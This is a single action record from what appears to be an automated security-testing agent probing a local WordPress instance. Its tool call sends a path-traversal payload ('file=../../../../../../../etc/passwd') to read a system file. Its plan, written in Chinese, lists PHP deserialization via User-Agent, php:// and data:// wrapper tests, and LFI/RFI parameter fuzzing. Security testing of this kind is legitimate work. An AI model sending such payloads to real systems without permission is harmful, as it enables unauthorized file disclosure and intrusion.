# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200/301/404, record body size and keywords","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"file=../../../../../../../etc/passwd","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/wp-content/themes/twentytwentytwo/style.css"},"identifier":"theme_path_lfi_test","next_movements":[{"content":"主题路径文件包含测试：对/wp-content/themes/twentytwentytwo/等已知主题路径测试文件包含","id":"theme_path_lfi","op":"doing"},{"content":"User-Agent注入PHP序列化payload或反序列化利用测试","id":"user_agent_php_serialize","op":"doing"},{"content":"PHP包装器测试：测试php://input、php://filter、data://等包装器是否被过滤","id":"php_wrapper_test","op":"doing"},{"content":"HTTP参数深度fuzzing：测试?file=/etc/passwd、?page=/etc/passwd、?include=/etc/passwd等参数是否存在LFI/RFI","id":"lfi_param_fuzzing","op":"doing"}]}
```

